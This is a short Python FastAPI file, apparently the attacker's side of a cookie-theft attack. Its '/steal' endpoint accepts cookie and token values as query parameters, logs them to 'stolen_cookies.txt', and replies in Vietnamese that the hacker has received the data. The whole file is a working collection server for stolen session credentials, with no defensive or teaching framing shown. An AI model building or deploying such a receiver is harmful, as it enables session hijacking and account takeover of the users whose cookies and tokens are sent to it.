from fastapi import FastAPI, Request
import datetime

app = FastAPI()

@app.get("/steal")
def steal(cookie: str = None, token: str = None):
    log_entry = f"[{datetime.datetime.now()}] "
    if cookie:
        log_entry += f"COOKIE: {cookie} "
    if token:
        log_entry += f"TOKEN: {token} "
    log_entry += "\n"
    print(log_entry)
    with open("stolen_cookies.txt", "a") as f:
        f.write(log_entry)
    return {"status": "Hacker đã nhận được dữ liệu!"}